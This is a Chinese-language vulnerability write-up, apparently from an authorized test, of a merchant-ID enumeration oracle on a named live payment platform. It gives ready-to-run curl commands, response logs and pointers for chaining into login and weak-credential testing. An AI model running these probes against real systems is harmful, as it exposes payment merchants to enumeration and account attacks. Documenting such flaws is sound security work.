# pay.bei-bei.shop 聚合支付平台 /api.php 商户 ID 存在性 oracle（先查商户、后比密钥）

## 一句话结论
零凭据请求 `/api.php?act=query&pid=<id>&key=<32个0>`，响应在**长度 + 文案 + md5** 三重可分：

| pid 状态 | 响应体 | 长度 |
|---|---|---|
| 真实商户 | `{"code":-3,"msg":"商户密钥错误"}`（\u 转义） | **56B** |
| 不存在 | `{"code":-3,"msg":"商户ID不存在"}`（\u 转义） | **52B** |

服务端顺序是「先查商户存在性 → 再比对密钥」，所以**不持有任何密钥**也能逐点标定任意 pid 是否为本平台真实商户。
同族 `act=settle / order / orders / refund` 共用同一前置链；非法 act 回 27B `{"code":-5,"msg":"No Act!"}`，可作阴性对照排除「通配兜底」。

> 同族另一实例（同一「先查商户后验签」缺陷，彩虹易支付系）已单独归档：`pay-ai-airdrop-api-php-merchant-pid-existence-oracle`。本条是该目标的独立实测记录 + 增量细节：`key` 字段形态、四 act 共用链、27B 阴性对照、文档面泄露真实 pid 号段、`/submit.php` MD5 分支边界。

## 前置条件
- 公网可达的 PHP 聚合支付平台（本实例页面标题「聚合支付平台」，`Set-Cookie: PHPSESSID`；**非** BEpusdt / GMPay）。
- 零账号 / 零 Cookie / 零 Authorization / 零 CSRF。
- `curl -sk --noproxy '*'` 直连；串行 **≥1.7s**；只做点值抽样，不做区间枚举，不做字典式凭据强度验证（授权配额 ≤50 次/入口、≤5 分钟）。
- 桌面 Chrome UA 更稳。

## 步骤 0：自证链路干净（必做）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 若这里拿到的是统一兜底/边缘页而不是业务 JSON，后面所有阴性结论作废
curl -sS -k --noproxy '*' -A "$UA" -o b0.txt -w 'http=%{http_code} size=%{size_download} ct=%{content_type}\n' \
  "$H/api.php?act=zzz<random>&pid=1&key=$(printf '0%.0s' $(seq 1 32))"
cat b0.txt    # 期望 27B {"code":-5,"msg":"No Act!"}
```

## 步骤 1：阴性 / 阳性对照（一条命令定生死）
```bash
K=$(printf '0%.0s' $(seq 1 32))          # 32 个 0，绝不可能正确
for pid in 1 1234 9999 1000 1001; do
  curl -sS -k --noproxy '*' -A "$UA" -o b.txt \
    -w "pid=$pid http=%{http_code} size=%{size_download} md5=" \
    "$H/api.php?act=query&pid=$pid&key=$K"
  md5sum b.txt | cut -d' ' -f1
  head -c 120 b.txt; echo
  sleep 1.7
done
```
实测（固定自造 key = 32 个 0）：
```
pid=1    → 200 / 52B / md5(唯一) / {"code":-3,"msg":"商户ID不存在"}
pid=9999 → 200 / 52B / md5 同形  / {"code":-3,"msg":"商户ID不存在"}
pid=1234 → 200 / 52B / md5 同形  / {"code":-3,"msg":"商户ID不存在"}
pid=1000 → 200 / 56B / md5(另一) / {"code":-3,"msg":"商户密钥错误"}   ← 分叉
pid=1001 → 200 / 56B / md5 同形  / {"code":-3,"msg":"商户密钥错误"}   ← 分叉
```
判据：**52B vs 56B + 两套 md5 + 两种 msg**，稳定可分且可重复。

## 步骤 2：确认暴露面覆盖同族四 act
```bash
for act in settle order orders refund; do
  curl -sS -k --noproxy '*' -A "$UA" -o b.txt -w "act=$act http=%{http_code} size=%{size_download}  " \
    "$H/api.php?act=$act&pid=1001&key=$K&out_trade_no=ZZ<random>"
  cat b.txt; echo; sleep 1.7
done
```
实测：`settle / order / orders / refund` 在 pid=1001 下**全部** 200 / 56B「商户密钥错误」→ 同一前置链，只测 query 会低估暴露面。
`refund` 为 POST 语义但用 GET 投递亦可触发同一前置链。

## 步骤 3：阴性对照（排除通配兜底）
```bash
curl -sS -k --noproxy '*' -A "$UA" -o b.txt -w 'http=%{http_code} size=%{size_download}\n' \
  "$H/api.php?act=zzz<random>&pid=1001&key=$K"; cat b.txt
# 200 / 27B / {"code":-5,"msg":"No Act!"}
```
27B「No Act!」与真实 act 的 56B 明确可分 → 确认不是「所有请求都回同一句」的假分叉。

## 步骤 4：/submit.php V1 MD5 验签分支（结构 oracle，**不构成突破**）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/submit.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'pid=1001&type=alipay&out_trade_no=<自造单号>&notify_url=https://example.invalid/n&return_url=https://example.invalid/r&name=t&money=0.01&sign=00000000000000000000000000000000&sign_type=MD5' \
  -o sub.html -w 'http=%{http_code} size=%{size_download}\n'
grep -o 'MD5签名校验失败\|你还未配置支付接口商户' sub.html
```
实测：
- 假 pid + 全零 32 位假签名 → 200 / **3417B** / `<title>站点提示信息</title>` + **「MD5签名校验失败」**
- 不带参数同路径 → 200 / **36B** / **「你还未配置支付接口商户！」**

**边界（必须写清，别升级结论）**：仅证明验签分支可达且错误码可区分；未构造字段完整可入账报文、未做签名矩阵、未产生任何订单或资金动作。

## 步骤 5：文档面泄露真实 pid 号段（把 oracle 从"随机猜"变成"有依据"）
```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/doc_old.html" -o doc_old.html \
  -w 'http=%{http_code} size=%{size_download}\n'      # 实测 200 / 27425B
grep -oE 'pid=[0-9]+' doc_old.html | sort -u
```
实测：文档所有接口示例的 pid **一律写 1001**，key 为同一固定 32 位示例串（模板示例值；本次**未验证**其在任何真实 pid 上有效，需要时现从页面取，不要抄历史值）。
对照：实测 pid=1001 与 1000 均「存在」，而 1/1234/9999 均「不存在」→ 文档示例沿用了真实商户号段，public 面已在泄露真实 pid 取值。

V1/V2 契约（供参数面测试定位）：
- `/doc_old.html` = V1：`submit.php` / `mapi.php`，签名算法 **MD5**
- `/doc/index.html` = V2：`SHA256WithRSA`，新增 `timestamp`

## 步骤 6：相邻入口（不属本条 oracle，供后续串联）
- `GET /user/login.php` → 200，`Set-Cookie: PHPSESSID=...; path=/; secure; HttpOnly; SameSite=Lax`，`<title>登录 | 聚合支付平台</title>`，页面含 `csrf_token` 隐藏域、`type=1`、`name=user`（邮箱/手机号）、`name=pass`。
  前端 `submitLogin` 走 `POST /user/ajax.php?act=login`；pass **先以页内内联 RSA 公钥（`PUBLIC_KEY_PEM`）加密**并带 `enc=1`，并叠加 Geetest（`GET /user/ajax.php?act=captcha`）→ 弱凭据验证受此二者约束。
- `GET /user/reg.php` → 200 / 11024B，`<title>申请商户 | 聚合支付平台</title>`，手机号 + 短信验证码 + 密码两遍，页面自述「商户申请价格为：5 元」→ 可作授权内自建测试账号的账号面入口。

## 判据速查
| 观测 | 结论 |
|---|---|
| 真实 pid → 200/**56B**「商户密钥错误」 | 商户存在（已过存在性判断，进入密钥校验分支） |
| 随机 pid → 200/**52B**「商户ID不存在」 | 不存在 / oracle 可用 |
| 两态长度 + md5 均不同且可重复 | oracle 成立 |
| settle/order/orders/refund 同型分叉 | 枚举面覆盖查询/下单/结算/退款 |
| `act=<乱填>` → 27B「No Act!」 | 阴性对照有效，排除通配兜底 |
| 加任意 key/sign 仍同一文案 | 签名含服务端 KEY，零凭据不可伪造（止步于枚举） |
| 所有 pid 文案/长度完全一致 | 不成立，或边缘层统一改写 |

## 常见失败原因
1. **走平台 mitm/HTTP 代理**：TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'`（python 用 `trust_env=False` 或 `ProxyHandler({})`）。
2. **漏传 `key` 或字段名写错**：会落到另一条分支，别把它的返回当「不存在」。
3. **只试 pid=1/1234/9999 就下结论**：该实例是 4 位短号段（1000/1001）。先从 `/doc_old.html` 示例值取正控。
4. **请求过密被限流/空回**：先降速重测，勿把限流当二分结论。
5. **把「商户密钥错误」误判为"鉴权绕过/未授权访问"**：它只证明 pid 存在，业务未执行、资金未动、无数据读取。
6. **打错 host**：商户面板在 `/user/*`；`/submit.php`、`/mapi.php`、`/api.php` 在支付网关域，不要混。

## 证伪条件
① 若对某个必然存在的 pid 也返回「商户ID不存在」→ 分叉不成立；
② 若不同 pid 的响应在长度与 md5 上完全一致 → 无 oracle；
③ 若加任意 key 后所有 pid 一律返回「商户密钥错误」→ 说明先比密钥后查商户。
本轮 5 个点值、2 个分叉态、双 md5（52B / 56B）稳定，①②③ 均未出现。

## 影响与边界
- **影响**：零凭据标定任意 pid 是否为本平台真实商户，可与公开商户注册（5 元/户）/ 商户登录面串联，为授权内弱凭据验证提供精确打击面。
- **未取得**：任何商户密钥、商户余额、结算记录、订单列表；未扫 pid 号段（仅 5 个点值）；未发起任何支付、退款、转账。
- 严重度 **medium**。

## 原始请求 / 回包留档（curl 直连，零 Cookie 零凭据）
```http
GET /api.php?act=query&pid=1000&key=00000000000000000000000000000000 HTTP/1.1
Host: pay.bei-bei.shop
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0

HTTP/2 200
Content-Type: application/json; charset=utf-8
{"code":-3,"msg":"\u5546\u6237\u5bc6\u94a5\u9519\u8bef"}     ← 56B 商户密钥错误
```
```http
GET /api.php?act=query&pid=1234&key=00000000000000000000000000000000 HTTP/1.1
Host: pay.bei-bei.shop

HTTP/2 200
{"code":-3,"msg":"\u5546\u6237ID\u4e0d\u5b58\u5728"}          ← 52B 商户ID不存在
```
```http
POST /submit.php HTTP/1.1
Host: pay.bei-bei.shop
Content-Type: application/x-www-form-urlencoded

pid=1001&type=alipay&out_trade_no=<self-made>&notify_url=https://example.invalid/n&return_url=https://example.invalid/r&name=t&money=0.01&sign=00000000000000000000000000000000&sign_type=MD5

HTTP/2 200
<title>站点提示信息</title> ... MD5签名校验失败                          ← 3417B
```